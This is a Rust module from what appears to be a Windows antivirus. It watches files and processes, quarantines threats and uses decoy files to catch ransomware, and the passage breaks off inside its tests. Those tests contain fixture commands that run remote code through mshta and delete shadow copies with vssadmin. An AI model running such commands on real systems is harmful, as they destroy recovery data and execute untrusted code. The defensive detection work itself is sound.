//! Background protection: checks new and changed files, and every program that starts.
use crate::engine::{self, Engine, Level, Verdict};
use crate::notifications::{self, Alert};
use crate::{clam, quarantine, scan, store, update, win};
use notify::{EventKind, RecursiveMode, Watcher};
use std::collections::{HashMap, HashSet};
use std::fs::{self, File, TryLockError};
use std::io::Read;
use std::path::{Component, Path, PathBuf};
use std::sync::atomic::{AtomicU64, Ordering::Relaxed};
use std::sync::{Arc, Mutex, RwLock, mpsc};
use std::time::{Duration, Instant};
use windows_sys::Win32::UI::Shell::FOLDERID_UserProfiles;

// Declared here because the guard was their only user.
#[path = "ransom.rs"]
pub mod ransom;
#[path = "script.rs"]
mod script;

const SHARING_VIOLATION: i32 = 32;
/// Ransomware usually starts encrypting soon after launch.
const RECENT_START: Duration = Duration::from_secs(600);

/// The activity log shows which files were on this PC and when, so it does not go back forever.
const LOG_DAYS: u64 = 30;
const LOG_EVENTS: usize = 2000;

/// Files not fully checked because of an unreadable hash list since the last log entry about them.
static LISTLESS: AtomicU64 = AtomicU64::new(0);

type Shared = Arc<RwLock<Arc<Engine>>>;

fn lock_path() -> PathBuf {
    store::data_dir().join("guard.lock")
}
fn stop_path() -> PathBuf {
    store::data_dir().join("guard.stop")
}

pub fn is_running() -> bool {
    File::open(lock_path()).is_ok_and(|f| matches!(f.try_lock_shared(), Err(TryLockError::WouldBlock)))
}

const RUN_KEY: &str = r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run";

/// Installs this .exe for the current user, starts protection now and at every sign-in.
pub fn turn_on() -> Result<(), String> {
    let err = |e: std::io::Error| e.to_string();
    let installed = store::data_dir().join("Holdfast.exe");
    let me = std::env::current_exe().map_err(err)?;
    if me != installed {
        // Read everything before stopping anything, so a failure here leaves the old copy running.
        let program = fs::read(&me).map_err(err)?;
        let dll = me.with_file_name("holdfast_amsi.dll");
        let dll = dll.is_file().then(|| fs::read(dll)).transpose().map_err(err)?;
        let was_running = is_running();
        stop()?;
        if let Err(e) = store::write_atomic(&installed, &program) {
            // The write is atomic, so the old copy is intact: put protection back as it was.
            if was_running && installed.is_file() {
                let _ = win::hidden(&installed).arg("guard").spawn();
            }
            return Err(format!("Holdfast could not be updated, so the installed copy keeps running: {e}"));
        }
        // The AMSI provider and the service installer look for it beside the program. Without it only those lack it.
        if let Some(dll) = dll
            && let Err(e) = store::write_atomic(&installed.with_file_name("holdfast_amsi.dll"), &dll)
        {
            store::log_event("warning", format!("The AMSI provider could not be copied beside Holdfast: {e}"));
        }
    }
    crate::install::register(&installed);
    let ok = win::hidden(win::system32("reg.exe"))
        .args(["add", RUN_KEY, "/v", "Holdfast", "/t", "REG_SZ", "/f", "/d"])
        .arg(format!("\"{}\" guard", installed.display()))
        .output()
        .is_ok_and(|o| o.status.success());
    // Started first, so that a missing sign-in entry does not leave this session unprotected too.
    win::hidden(&installed).arg("guard").spawn().map_err(err)?;
    if !wait_until(true) {
        return Err("protection did not start".into());
    }
    ok.then_some(()).ok_or("protection is on, but Holdfast could not be added to the sign-in programs".into())
}

pub fn turn_off() -> Result<(), String> {
    // Fails when the entry is already gone, which is the goal anyway.
    let _ = win::hidden(win::system32("reg.exe")).args(["delete", RUN_KEY, "/v", "Holdfast", "/f"]).output();
    stop()
}

fn stop() -> Result<(), String> {
    if is_running() {
        fs::write(stop_path(), "").map_err(|e| e.to_string())?;
    }
    wait_until(false).then_some(()).ok_or("protection did not stop".into())
}

fn wait_until(running: bool) -> bool {
    (0..150).any(|_| {
        let done = is_running() == running;
        if !done {
            std::thread::sleep(Duration::from_millis(100));
        }
        done
    })
}

/// Everywhere a normal program can write. Programs started from anywhere else are checked at launch.
fn watch_roots() -> Vec<PathBuf> {
    #[cfg(debug_assertions)] // Tests must never touch real files or processes.
    if let Some(p) = std::env::var_os("HOLDFAST_WATCH") {
        return vec![p.into()];
    }
    ["USERPROFILE", "ProgramData", "PUBLIC"].iter().filter_map(|v| std::env::var_os(v).map(PathBuf::from)).collect()
}

fn may_stop(path: &Path) -> bool {
    #[cfg(debug_assertions)]
    if let Some(p) = std::env::var_os("HOLDFAST_WATCH") {
        return win::starts_with_ignore_case(path, Path::new(&p));
    }
    let _ = path;
    true
}

/// A path for the activity log: `~` for the user's folder, whose name is often a person's, and no middle when it is long.
fn brief(path: &Path) -> String {
    let profiles = win::known_folder(&FOLDERID_UserProfiles).unwrap_or_default();
    let below = |base: &Path| base.components().count() + 1;
    let (root, skip) = match path.components().next() {
        _ if profiles.has_root() && win::starts_with_ignore_case(path, &profiles) && path.components().count() > below(&profiles) => {
            ("~".into(), below(&profiles))
        }
        Some(Component::Prefix(p)) => (p.as_os_str().to_string_lossy().into_owned(), 1),
        _ => (String::new(), 0),
    };
    let names = path.components().skip(skip).filter(|c| matches!(c, Component::Normal(_)));
    let names: Vec<_> = names.map(|c| c.as_os_str().to_string_lossy()).collect();
    match &names[..] {
        [first, _, .., parent, name] if names.len() > 4 => format!(r"{root}\{first}\…\{parent}\{name}"),
        _ => format!(r"{root}\{}", names.join(r"\")),
    }
}

/// Drops events that are too old or too many, and the command lines that older versions stored.
fn prune_log(dir: &Path) -> std::io::Result<()> {
    for name in ["events.jsonl", "events.old.jsonl"] {
        let path = dir.join(name);
        let data = match fs::read(&path) {
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => continue,
            data => data?,
        };
        let text = String::from_utf8_lossy(&data);
        let events = text.lines().filter_map(|l| serde_json::from_str::<store::Event>(l).ok());
        let mut kept: Vec<_> = events.filter(|e| store::now().saturating_sub(e.time) < LOG_DAYS * 24 * 3600).collect();
        kept.drain(..kept.len().saturating_sub(LOG_EVENTS));
        let mut new = String::new();
        for mut event in kept {
            if let Some(end) = event.text.find(". Command: ") {
                event.text.truncate(end);
            }
            new += &(serde_json::to_string(&event)? + "\n");
        }
        // An event that was added meanwhile would be lost. The next run tries again.
        if new.as_bytes() != data && fs::metadata(&path)?.len() == data.len() as u64 {
            store::write_atomic(&path, new.as_bytes())?;
        }
    }
    Ok(())
}

fn defer_to_service(service: bool, running: impl FnOnce() -> bool) -> bool {
    // The user guard stands by while SYSTEM owns file and process responses.
    !service && running()
}

fn refresh(roots: &[(PathBuf, bool)], planted: &mut Vec<PathBuf>) {
    let folders: HashSet<_> = roots.iter().flat_map(|(root, profiles)| ransom::folders(root, *profiles)).collect();
    planted.retain(|p| p.parent().is_some_and(|dir| folders.contains(dir)));
    for path in folders.iter().flat_map(|dir| ransom::plant(dir)) {
        // A changed decoy must stay armed until the queued tamper check sees it.
        if !planted.contains(&path) {
            planted.push(path);
        }
    }
}

pub fn run() -> Result<(), String> {
    run_as(false)
}

pub fn run_as(service: bool) -> Result<(), String> {
    let lock = File::create(lock_path()).map_err(|e| e.to_string())?;
    if lock.try_lock().is_err() {
        return Ok(()); // already running
    }
    let _ = fs::remove_file(stop_path());
    win::lower_priority();
    let engine: Shared = Arc::new(RwLock::new(Arc::new(Engine::load())));

    // Watch before anything slow, so files that arrive during startup are not missed.
    let (tx, rx) = mpsc::channel();
    let mut watcher = notify::recommended_watcher(tx).map_err(|e| e.to_string())?;
    let mut watched = Vec::new();
    let profiles = win::known_folder(&FOLDERID_UserProfiles).ok();
    for root in watch_roots() {
        match watcher.watch(&root, RecursiveMode::Recursive) {
            Ok(()) => {
                watched.push((root.clone(), profiles.as_ref() == Some(&root)));
            }
            Err(e) => store::log_event("warning", format!("Cannot watch {}: {}", brief(&root), without_paths(e))),
        }
    }
    if watched.is_empty() {
        return Err("no folder could be watched".into());
    }
    if current(&engine).rules_loaded {
        store::log_event("info", "Protection is on");
    } else {
        store::log_event("warning", "Guard started without usable malware rules. Trying to download them.");
    }

    if service {
        // SYSTEM may open the VPN's folder without asking the user.
        crate::vpn::protect_stored();
    }
    let shared = engine.clone();
    std::thread::spawn(move || watch_processes(&shared, service));
    let shared = engine.clone();
    std::thread::spawn(move || keep_updated(&shared, service));
    let dns_stop = Arc::new(std::sync::atomic::AtomicBool::new(false));
    if !service {
        let stop = dns_stop.clone();
        std::thread::spawn(move || notifications::follow_service(&stop));
        let stop = dns_stop.clone();
        std::thread::spawn(move || crate::tray::run(stop));
    }
    let dns_flag = dns_stop.clone();
    let shared = engine.clone();
    std::thread::spawn(move || {
        crate::web::run_dns_loop(
            crate::web::LISTEN_ADDR,
            &dns_flag,
            || crate::web::is_enabled() && !defer_to_service(service, crate::service::running),
            || current(&shared),
            // Only the entry on the list: the rest of the name can identify the user or what was looked at.
            |_, matched| {
                store::log_event("blocked", format!("Web Shield blocked {matched}"));
                notifications::notify(Alert::SiteBlocked);
            },
        );
    });
    watch_files(&engine, &rx, &watched, service);
    dns_stop.store(true, std::sync::atomic::Ordering::Relaxed);
    clam::stop();
    store::log_event("info", "Protection is off");
    Ok(())
}

/// A watching error in words, without the files it was about.
fn without_paths(mut e: notify::Error) -> notify::Error {
    e.paths.clear();
    e
}

fn current(engine: &Shared) -> Arc<Engine> {
    engine.read().unwrap().clone()
}

/// Starts ClamAV, refreshes definitions daily and swaps in a new engine whenever detection data changes.
fn keep_updated(engine: &Shared, service: bool) {
    let mut next_update = Instant::now();
    let mut next_clam = Instant::now();
    let mut next_prune = Instant::now();
    let mut clam_error = String::new();
    let mut use_clam = false;
    let mut told_stale = false;
    // Not at once: sign-in is busy enough. The service never updates the app; the user does, from the app.
    let mut next_release = Instant::now() + Duration::from_secs(600);
    loop {
        if !service && Instant::now() >= next_release {
            crate::release::daily_check();
            next_release = Instant::now() + Duration::from_secs(24 * 3600);
        }
        let mut reload = false;
        if Instant::now() >= next_prune {
            if let Err(e) = prune_log(&store::data_dir()) {
                store::log_event("warning", format!("Old activity could not be deleted: {e}"));
            }
            log_listless();
            next_prune = Instant::now() + Duration::from_secs(3600);
        }
        if Instant::now() >= next_clam {
            if let Err(e) = clam::start()
                && e != clam_error
            {
                store::log_event("warning", format!("ClamAV is off: {e}"));
                clam_error = e;
            }
            use_clam = clam::is_ready();
            // A list that was only locked keeps its size and date, so the version below never shows that it is back.
            reload = !current(engine).lists_loaded && engine::lists_readable();
            next_clam = Instant::now() + Duration::from_secs(30);
        }
        if Instant::now() >= next_update && (!current(engine).rules_loaded || update::is_due()) {
            next_update = Instant::now() + Duration::from_secs(3600);
            match update::run() {
                Ok(s) => store::log_event("info", s),
                Err(e) => store::log_event("warning", format!("Update failed, will retry in an hour: {e}")),
            }
            // Once per stretch of failures, so an offline PC is not nagged every hour.
            let stale = update::is_stale();
            // While the service runs, its own alert reaches this desktop through the feed.
            if stale && !told_stale && !defer_to_service(service, crate::service::running) {
                notifications::notify(Alert::DefinitionsStale);
            }
            told_stale = stale;
        }
        if reload || current(engine).version != engine::definitions_version() ^ use_clam as u64 {
            let new = Arc::new(Engine::load());
            *engine.write().unwrap() = new;
            log_listless();
        }
        std::thread::sleep(Duration::from_secs(1));
    }
}

/// One entry for all of them, because with an unreadable list it would otherwise be one for every file.
fn log_listless() {
    let count = LISTLESS.swap(0, Relaxed);
    if count > 0 {
        store::log_event("warning", format!("Not fully checked: {count} files, because {}. Run a scan once it is readable", engine::LIST_UNREADABLE));
    }
}

/// The user's trusted files, read fresh because one may have been restored a moment ago. Waits for a short lock, since a
/// threat is left alone without the list.
pub fn trusted_files() -> std::io::Result<HashSet<store::Hash>> {
    let began = Instant::now();
    loop {
        match store::read_list("allowed.txt") {
            Err(e) if e.raw_os_error() == Some(SHARING_VIOLATION) && began.elapsed() < Duration::from_secs(3) => {
                std::thread::sleep(Duration::from_millis(100));
            }
            list => return list,
        }
    }
}

fn respond(file: &Path, verdict: Verdict, process: Option<&win::Process>) -> Option<std::io::Error> {
    let f = match verdict {
        Verdict::Clean => return None,
        Verdict::Incomplete(why) => {
            if file.exists() {
                if why == engine::LIST_UNREADABLE {
                    LISTLESS.fetch_add(1, Relaxed);
                } else {
                    store::log_event("info", format!("Not fully checked: {} ({why})", brief(file)));
                }
            }
            return None;
        }
        Verdict::Found(f) => f,
    };
    let trusted = trusted_files();
    if trusted.as_ref().is_ok_and(|list| list.contains(&f.sha256)) {
        return None;
    }
    let path = brief(&f.path);
    if f.level == Level::Suspicious {
        store::log_event("warning", format!("Suspicious, left in place: {path} ({})", f.threat));
        return None;
    }
    // The user may have trusted this very file, so it is neither stopped nor moved.
    if let Err(e) = trusted {
        store::log_event("warning", format!("Threat NOT removed: {path} ({}): the list of files you trust could not be read: {e}", f.threat));
        notifications::notify(Alert::TrustListUnreadable);
        return None;
    }
    let running = process.is_some_and(|p| p.path().as_ref() == Some(&f.path));
    if let Some(p) = process
        && !p.kill()
    {
        store::log_event("warning", format!("Could not stop {path}"));
    }
    let request_block = running || f.path.extension().is_some_and(|e| ["exe", "com", "scr"].iter().any(|s| e.eq_ignore_ascii_case(s)));
    let result = quarantine::add_with_firewall(&f, request_block);
    if running || (result.is_ok() && request_block) {
        crate::firewall::block(&f.path);
    }
    match result {
        Ok(()) => {
            store::log_event("blocked", format!("Quarantined {path} ({})", f.threat));
            notifications::notify(Alert::Quarantined);
        }
        // Still being written: the caller tries again.
        Err(e) if process.is_none() && e.raw_os_error() == Some(SHARING_VIOLATION) => return Some(e),
        Err(e) => {
            store::log_event("warning", format!("Threat NOT removed: {path} ({}): {e}", f.threat));
            notifications::notify(Alert::NotRemoved);
        }
    }
    None
}

struct Pending {
    due: Instant,
    tries: u32,
}

fn watch_files(engine: &Shared, rx: &mpsc::Receiver<notify::Result<notify::Event>>, roots: &[(PathBuf, bool)], service: bool) {
    const SETTLE: Duration = Duration::from_millis(300);
    let pool = rayon::ThreadPoolBuilder::new().num_threads(8).build().expect("guard threads");
    let own = store::data_dir();
    let canaries = Arc::new(Mutex::new(Vec::new()));
    let mut next_refresh = Instant::now();
    let mut pending: HashMap<PathBuf, Pending> = HashMap::new();
    let (retry_tx, retry_rx) = mpsc::channel();
    while !stop_path().exists() {
        if defer_to_service(service, crate::service::running) {
            pending.clear();
            for _ in rx.try_iter().take(4096) {}
            for _ in retry_rx.try_iter() {}
            next_refresh = Instant::now();
            std::thread::sleep(Duration::from_millis(250));
            continue;
        }
        if Instant::now() >= next_refresh {
            refresh(roots, &mut canaries.lock().unwrap());
            next_refresh = Instant::now() + Duration::from_secs(300);
        }
        let first = rx.recv_timeout(Duration::from_millis(100)).ok();
        for event in first.into_iter().chain(rx.try_iter()).take(4096) {
            match event {
                Ok(e) => {
                    if e.need_rescan() {
                        // Windows dropped events under heavy load, so look at the usual landing spots again.
                        store::log_event("warning", "Too many file changes at once, checking key folders again");
                        let landing = scan::quick_targets().into_iter().filter(|p| {
                            may_stop(p) && roots.iter().any(|(root, _)| win::starts_with_ignore_case(p, root))
                        });
                        for f in landing.flat_map(|t| {
                            // A huge Temp must not delay rechecking the next profile's Startup.
                            let limit = if t.file_name().is_some_and(|n| n.eq_ignore_ascii_case("Temp")) { 4096 } else { usize::MAX };
                            walkdir::WalkDir::new(t).max_depth(scan::QUICK_DEPTH).into_iter()
                                .take(limit).flatten().filter(|e| e.file_type().is_file())
                        }) {
                            pending.entry(f.into_path()).or_insert(Pending { due: Instant::now(), tries: 0 });
                        }
                        // Mass encryption causes this overload. A missing decoy may just have been deleted by the user.
                        for f in canaries.lock().unwrap().iter().filter(|c| c.exists()) {
                            pending.entry(f.clone()).or_insert(Pending { due: Instant::now(), tries: 0 });
                        }
                    }
                    if matches!(e.kind, EventKind::Create(_) | EventKind::Modify(_) | EventKind::Any) {
                        for path in e.paths.into_iter().filter(|p| !p.starts_with(&own)) {
                            // Each write restarts the wait, so a download is checked once, when it is complete.
                            pending.insert(path, Pending { due: Instant::now() + SETTLE, tries: 0 });
                        }
                    }
                }
                Err(e) => store::log_event("warning", format!("File watching problem: {}", without_paths(e))),
            }
        }
        for (path, p) in retry_rx.try_iter() {
            pending.entry(path).or_insert(p);
        }
        let now = Instant::now();
        let due: Vec<_> = pending.extract_if(|_, p| p.due <= now).collect();
        // Each file is its own job, so one slow document cannot hold up the next threat.
        for (path, p) in due {
            let (engine, retry, canaries) = (current(engine), retry_tx.clone(), canaries.clone());
            pool.spawn(move || {
                let busy = check_canary(&canaries, &path).or_else(|| check_file(&engine, &mut engine.scanner(), &path));
                let Some(busy) = busy else { return };
                if p.tries >= 20 {
                    store::log_event("warning", format!("Could not check {}: {busy}", brief(&path)));
                    return;
                }
                let due = Instant::now() + Duration::from_millis(250 * (p.tries as u64 + 1));
                let _ = retry.send((path, Pending { due, tries: p.tries + 1 }));
            });
        }
    }
}

/// Raises the alarm when a decoy was changed. Returns the error when it is locked, so it can be tried again.
fn check_canary(canaries: &Mutex<Vec<PathBuf>>, path: &Path) -> Option<std::io::Error> {
    // The name check keeps ordinary files from waiting on the lock.
    if !ransom::is_canary(path) {
        return None;
    }
    // Held during the response, so decoys changed together lead to one response.
    let mut canaries = canaries.lock().unwrap();
    if !canaries.iter().any(|c| c == path) {
        return None;
    }
    match ransom::is_tampered(path) {
        Ok(false) => return None,
        Ok(true) => stop_ransomware(path),
        Err(e) => return (e.raw_os_error() == Some(SHARING_VIOLATION)).then_some(e),
    }
    // Every decoy changed so far belongs to this alarm. The untouched ones stay armed.
    canaries.retain(|c| !ransom::is_tampered(c).unwrap_or(false));
    None
}

/// Windows does not tell who wrote a file without a driver, so the culprit is a guess. It is stopped only
/// when a single program fits, because stopping the wrong one could lose the user's work.
fn stop_ransomware(canary: &Path) {
    let changed = format!("Possible ransomware: decoy file {} was changed", brief(canary));
    let suspects = recent_unknown_programs();
    let Some(path) = only_program(suspects.iter().map(|(_, path)| path.as_path())) else {
        let mut names: Vec<_> = suspects.iter().map(|(_, path)| brief(path)).collect();
        names.sort();
        names.dedup();
        let names = if names.is_empty() { "none".into() } else { names.join(", ") };
        store::log_event("warning", format!("{changed}. Nothing was stopped: no single program fits (candidates: {names})"));
        notifications::notify(Alert::RansomUnknown);
        return;
    };
    let guess = format!("{} (best guess: the only unsigned program started in the last 10 minutes)", brief(path));
    // Every copy is tried, even after one fails.
    let failed = suspects.iter().filter(|(process, _)| !process.kill()).count();
    crate::firewall::block(path);
    if failed == 0 {
        store::log_event("blocked", format!("{changed}. Stopped {guess}"));
        notifications::notify(Alert::RansomStopped);
    } else {
        store::log_event("warning", format!("{changed}. Could not stop {guess}"));
        notifications::notify(Alert::RansomRunning);
    }
}

/// `is_risky` accepts every .exe, so signed programs, Windows and Holdfast itself are ruled out as well.
fn recent_unknown_programs() -> Vec<(win::Process, PathBuf)> {
    let (own, windows) = (store::data_dir(), win::windows_dir());
    let me = std::env::current_exe().and_then(fs::read).ok();
    let fits = |process: &win::Process, path: &Path| {
        process.age().is_some_and(|age| age < RECENT_START)
            && may_stop(path)
            && engine::is_risky(path, &[])
            && ![&own, &windows].iter().any(|dir| win::starts_with_ignore_case(path, dir))
            && !win::is_signed(path)
            // The window may run from another copy than the guard.
            && fs::read(path).ok() != me
    };
    let ids = win::process_ids().into_iter().filter(|&p| p != std::process::id());
    let open = ids.filter_map(|pid| {
        let process = win::Process::open(pid)?;
        let path = process.path()?;
        Some((process, path))
    });
    open.filter(|(process, path)| fits(process, path)).collect()
}

/// The program all suspects are copies of, or nothing when there are none or several.
fn only_program<'a>(mut paths: impl Iterator<Item = &'a Path>) -> Option<&'a Path> {
    let first = paths.next()?;
    paths.all(|p| p == first).then_some(first)
}

/// Returns the error when another program has the file locked, so it can be tried again.
fn check_file(engine: &Engine, scanner: &mut yara_x::Scanner, path: &Path) -> Option<std::io::Error> {
    let meta = fs::symlink_metadata(path).ok()?;
    if !meta.is_file() || engine::is_cloud_only(&meta) {
        return None;
    }
    let mut head = [0; 16];
    let read = File::open(path).and_then(|mut f| f.read(&mut head));
    let len = match read {
        Ok(n) => n,
        // Only a locked program or script is worth waiting for. Browsers keep data files locked all day.
        Err(e) => return (e.raw_os_error() == Some(SHARING_VIOLATION) && engine::is_risky(path, &[])).then_some(e),
    };
    if engine::is_risky(path, &head[..len]) {
        return respond(path, engine.scan_file(scanner, path), None);
    }
    None
}

#[derive(Default)]
struct Memory {
    /// Cache keys of programs and scripts that were clean.
    clean: Mutex<HashSet<u64>>,
    /// Command lines already reported, so a scheduled task does not raise the same alarm all day.
    reported: Mutex<HashSet<String>>,
}

fn watch_processes(engine: &Shared, service: bool) {
    let pool = rayon::ThreadPoolBuilder::new().num_threads(4).build().expect("process threads");
    let mut seen: HashSet<u32> = HashSet::new();
    let memory: Arc<Memory> = Arc::default();
    loop {
        if defer_to_service(service, crate::service::running) {
            seen.clear();
            std::thread::sleep(Duration::from_millis(250));
            continue;
        }
        let ids: HashSet<u32> = win::process_ids().into_iter().collect();
        for &pid in ids.difference(&seen).filter(|&&p| p != std::process::id()) {
            // Opened right away, so the id still belongs to this program when the check ends.
            let Some(process) = win::Process::open(pid) else { continue };
            // Read now, because it is gone when the program ends.
            let command = process.command_line();
            let (engine, memory) = (current(engine), memory.clone());
            pool.spawn(move || {
                if let Some(command) = command {
                    check_script(&engine, &process, &command, &memory);
                }
                check_process(&engine, &process, &memory);
            });
        }
        seen = ids;
        std::thread::sleep(Duration::from_millis(250));
    }
}

fn check_process(engine: &Engine, process: &win::Process, memory: &Memory) {
    let Some(path) = process.path().filter(|p| may_stop(p)) else { return };
    if let Some(verdict) = check_once(engine, &path, memory) {
        respond(&path, verdict, Some(process));
    }
}

/// Nothing when the file is clean, was clean before and has not changed, or cannot be looked at.
fn check_once(engine: &Engine, path: &Path, memory: &Memory) -> Option<Verdict> {
    let key = scan::content_key(path, engine.version).ok()?;
    if memory.clean.lock().unwrap().contains(&key) {
        return None;
    }
    let verdict = engine.scan_file(&mut engine.scanner(), path);
    if matches!(verdict, Verdict::Clean) {
        memory.clean.lock().unwrap().insert(key);
        return None;
    }
    Some(verdict)
}

/// Looks at what a script host was told to run. The script has already started by now, so this limits the damage.
fn check_script(engine: &Engine, process: &win::Process, command: &str, memory: &Memory) {
    let Some(program) = process.path() else { return };
    if may_stop(&program)
        && let Some(why) = script::ransomware_command(&program, command)
    {
        if process.kill() {
            store::log_event("blocked", format!("Blocked ransomware rollback wipe: {why}"));
            notifications::notify(Alert::WipeBlocked);
        } else {
            store::log_event("warning", format!("Possible ransomware rollback wipe (could not stop): {why}"));
            notifications::notify(Alert::WipeRunning);
        }
        return;
    }
    let host = script::host(&program);
    if may_stop(&program) {
        let decoded = match host {
            Some("powershell" | "pwsh") => script::decoded(command),
            _ => None,
        };
        if let Some(domain) = engine.domains.find(command).or_else(|| engine.domains.find(decoded.as_deref()?)) {
            let program = brief(&program);
            store::log_event("warning", format!("{program} started with a URL on the web blocklist ({domain}). Nothing was stopped."));
            notifications::notify(Alert::SuspiciousUrl);
        }
    }
    let Some(host) = host else { return };
    let running = script::running(host, command);
    for path in script::named(host, command).into_iter().filter(|p| p.is_file() && may_stop(p)) {
        let Some(verdict) = check_once(engine, &path, memory) else { continue };
        if running.as_ref() == Some(&path) {
            respond(&path, verdict, Some(process));
            continue;
        }
        // The host may only be reading this file, or be a window the user works in, so it is left running.
        let malicious = matches!(&verdict, Verdict::Found(f) if f.level == Level::Malicious);
        if let Some(e) = respond(&path, verdict, None) {
            store::log_event("warning", format!("Threat NOT removed: {}: {e}", brief(&path)));
        }
        if malicious {
            let path = brief(&path);
            store::log_event("warning", format!("{host} was started with {path} and was not stopped. It may still be running it."));
            notifications::notify(Alert::ScriptRunning);
        }
    }
    if may_stop(&program) {
        report_fileless(host, command, memory);
    }
}

/// Only reports. Honest installers use the same tricks, and stopping one halfway could do harm.
fn report_fileless(host: &str, command: &str, memory: &Memory) {
    let why = script::suspicious(host, command);
    if why.is_empty() {
        return;
    }
    {
        let mut reported = memory.reported.lock().unwrap();
        // Each can be 32,000 characters long, so they are not kept forever.
        if reported.len() >= 1000 {
            reported.clear();
        }
        if !reported.insert(command.into()) {
            return;
        }
    }
    let text = format!("{host} was started in a way attacks often use: {}. Nothing was stopped", why.join(", "));
    let kind = if why == [script::ENCODED] { "info" } else { "warning" };
    store::log_event(kind, text);
    if kind == "warning" {
        notifications::notify(Alert::SuspiciousScript);
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn guard_regression_service_owns_protection_only_while_running() {
        assert!(defer_to_service(false, || true));
        assert!(!defer_to_service(true, || true));
        assert!(!defer_to_service(false, || false));
    }

    #[test]
    fn guard_regression_refresh_adds_profiles_without_disarming_changed_decoys() {
        let users = std::env::temp_dir().join(format!("hf-refresh-{}", std::process::id()));
        let roots = [(users.clone(), true)];
        let mut planted = Vec::new();
        fs::create_dir_all(users.join(r"ann\Documents")).unwrap();
        refresh(&roots, &mut planted);
        let changed = users.join(r"ann\Documents\passwords.txt");
        assert!(planted.contains(&changed));
        fs::write(&changed, "changed").unwrap();
        fs::create_dir_all(users.join(r"bob\Desktop")).unwrap();
        refresh(&roots, &mut planted);
        refresh(&roots, &mut planted);
        assert!(planted.contains(&changed));
        assert!(ransom::is_tampered(&changed).unwrap());
        assert!(planted.contains(&users.join(r"bob\Desktop\passwords.txt")));
        assert_eq!(planted.len(), 6);
        fs::remove_dir_all(users).unwrap();
    }

    #[test]
    fn alarms_about_commands_do_not_log_the_command() {
        const CHILD: &str = "HOLDFAST_LOG_TEST";
        let root = std::env::temp_dir().join(format!("hf-commands-{}", std::process::id()));
        // The data folder comes from the environment, which all tests share, so this one runs again as its own process.
        if let Some(root) = std::env::var_os(CHILD).map(PathBuf::from) {
            let memory = Memory::default();
            report_fileless("mshta", "mshta https://example.com/run?token=hunter2", &memory);
            // A harmless program with the name that matters, waiting for input.
            let program = root.join("vssadmin.exe");
            fs::copy(win::system32("cmd.exe"), &program).unwrap();
            let mut running = win::hidden(&program).stdin(std::process::Stdio::piped()).stdout(std::process::Stdio::null()).spawn().unwrap();
            let process = win::Process::open(running.id()).unwrap();
            check_script(&Engine::load(), &process, "vssadmin delete shadows /all hunter2", &memory);
            running.wait().unwrap();
            return;
        }
        fs::create_dir_all(&root).unwrap();
        let done = win::hidden(std::env::current_exe().unwrap())
            .args(["--exact", "guard::tests::alarms_about_commands_do_not_log_the_command"])
            .env(CHILD, &root).env("HOLDFAST_WATCH", &root).env("HOLDFAST_DATA", root.join("data"))
            .output().unwrap();
        let log = fs::read_to_string(root.join(r"data\events.jsonl")).unwrap();
        fs::remove_dir_all(&root).unwrap();
        assert!(done.status.success(), "{}", String::from_utf8_lossy(&done.stdout));
        assert!(log.contains("mshta runs code from the web") && log.contains("vssadmin tried to delete"), "the reasons stay: {log}");
        for part in ["hunter2", "example.com", "Command:", "/all"] {
            assert!(!log.contains(part), "{log}");
        }
    }

    #[test]
    fn unreadable_lists_leave_threats_in_place_and_log_unchecked_files_once() {
        use std::os::windows::fs::OpenOptionsExt;
        const CHILD: &str = "HOLDFAST_TRUST_TEST";
        let root = std::env::temp_dir().join(format!("hf-trust-{}", std::process::id()));
        // As its own process, for the same reason as the test above.
        let Some(root) = std::env::var_os(CHILD).map(PathBuf::from) else {
            fs::create_dir_all(&root).unwrap();
            let done = win::hidden(std::env::current_exe().unwrap())
                .args(["--exact", "guard::tests::unreadable_lists_leave_threats_in_place_and_log_unchecked_files_once"])
                .env(CHILD, &root).env("HOLDFAST_WATCH", &root).env("HOLDFAST_DATA", root.join("data"))
                .output().unwrap();
            fs::remove_dir_all(&root).unwrap();
            assert!(done.status.success(), "{}{}", String::from_utf8_lossy(&done.stdout), String::from_utf8_lossy(&done.stderr));
            return;
        };
        let logged = |part: &str| store::recent_events(100).iter().filter(|e| e.text.contains(part)).count();
        let path = root.join("sample.txt");
        fs::write(&path, "harmless").unwrap();
        let sha256 = <sha2::Sha256 as sha2::Digest>::digest(b"harmless").into();
        let found = || Verdict::Found(engine::Finding { path: path.clone(), threat: "Fixture".into(), level: Level::Malicious, sha256 });

        store::add_hashes("allowed.txt", [sha256]).unwrap();
        let list = store::data_dir().join("allowed.txt");
        let held = fs::OpenOptions::new().read(true).share_mode(0).open(&list).unwrap();
        assert!(respond(&path, found(), None).is_none() && path.exists(), "locked");
        assert_eq!(logged("Threat NOT removed"), 1);
        // A short lock is waited for, so the list still counts.
        let unlock = std::thread::spawn(move || {
            std::thread::sleep(Duration::from_millis(500));
            drop(held);
        });
        assert!(respond(&path, found(), None).is_none() && path.exists(), "trusted");
        unlock.join().unwrap();
        assert_eq!(logged("Threat NOT removed"), 1, "nothing to report about a trusted file");
        fs::write(&list, b"\xff\xfe").unwrap();
        assert!(respond(&path, found(), None).is_none() && path.exists(), "damaged");
        assert_eq!((logged("Threat NOT removed"), quarantine::list().len()), (2, 0));

        for _ in 0..3 {
            respond(&path, Verdict::Incomplete(engine::LIST_UNREADABLE.into()), None);
        }
        assert_eq!(logged("Not fully checked"), 0);
        log_listless();
        log_listless();
        assert_eq!((logged("Not fully checked: 3 files"), logged("Not fully checked")), (1, 1));
        respond(&path, Verdict::Incomplete("damaged archive".into()), None);
        assert_eq!(logged("(damaged archive)"), 1, "other reasons still name the file");

        fs::remove_file(&list).unwrap();
        assert!(respond(&path, found(), None).is_none() && !path.exists(), "a missing list trusts nothing");
        assert_eq!(quarantine::list().len(), 1);
    }

    #[test]
    fn old_and_surplus_events_and_stored_commands_are_dropped() {
        let dir = std::env::temp_dir().join(format!("hf-prune-{}", std::process::id()));
        fs::create_dir_all(&dir).unwrap();
        let day = 24 * 3600;
        let line = |days: u64, text: &str| {
            let event = store::Event { time: store::now() - days * day, kind: "warning".into(), text: text.into() };
            serde_json::to_string(&event).unwrap() + "\n"
        };
        let log = dir.join("events.jsonl");
        let texts = |path: &Path| -> Vec<String> {
            let text = fs::read_to_string(path).unwrap();
            text.lines().map(|l| serde_json::from_str::<store::Event>(l).unwrap().text).collect()
        };
        let mixed = line(31, "too old") + &line(29, "mshta was started: reason. Command: mshta hunter2") + &line(0, "new");
        fs::write(&log, &mixed).unwrap();
